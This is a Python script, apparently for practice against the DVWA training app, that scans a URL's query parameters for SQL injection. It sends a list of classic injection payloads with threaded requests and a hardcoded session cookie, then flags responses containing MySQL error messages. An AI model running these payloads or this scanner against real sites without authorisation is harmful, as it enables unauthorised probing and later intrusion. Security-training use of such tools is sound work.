import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import threading
from queue import Queue
import time

# ==============================
# CONFIG
# ==============================
THREADS = 5
DELAY = 0.5 
OUTPUT_FILE = "sqli_report.txt"

# --- ADD YOUR SESSION INFO HERE ---
# 1. Login to DVWA in your browser
# 2. Press F12 -> Application -> Cookies
# 3. Copy the value of PHPSESSID
COOKIES = {
    'PHPSESSID': 'r4pkn2ep8ksdchdcrsbev3neti',
    'security' : 'low'
}

PAYLOADS = ["'", "' OR '1'='1", "' OR 1=1--", '" OR "1"="1', "';--", "' OR 'a'='a"]
ERROR_PATTERNS = ["you have an error in your sql syntax", "warning: mysql", "unclosed quotation mark"]

url_queue = Queue()
lock = threading.Lock()

def log_result(data):
    with lock:
        with open(OUTPUT_FILE, "a") as f:
            f.write(data + "\n")

def is_vulnerable(response_text):
    for error in ERROR_PATTERNS:
        if error.lower() in response_text.lower():
            return True
    return False

def inject_payload(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = payload
    new_query = urlencode(params, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))

def scan_url(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params: return

    for param in params:
        for payload in PAYLOADS:
            test_url = inject_payload(url, param, payload)
            try:
                # ADDED THE COOKIES PARAMETER HERE
                response = requests.get(test_url, cookies=COOKIES, timeout=5)

                if is_vulnerable(response.text):
                    result = f"[VULNERABLE] {test_url}"
                    print(result)
                    log_result(result)
                time.sleep(DELAY)
            except requests.RequestException:
                continue

def worker():
    while not url_queue.empty():
        url = url_queue.get()
        scan_url(url)
        url_queue.task_done()

def main():
    print("🔍 SQL Injection Scanner Starting...")
    target = input("Enter URL (e.g., http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit): ")
    url_queue.put(target)
    
    for _ in range(THREADS):
        t = threading.Thread(target=worker)
        t.start()
    url_queue.join()
    print(f"\n✅ Scan complete. Results saved in {OUTPUT_FILE}")

if __name__ == "__main__":
    main()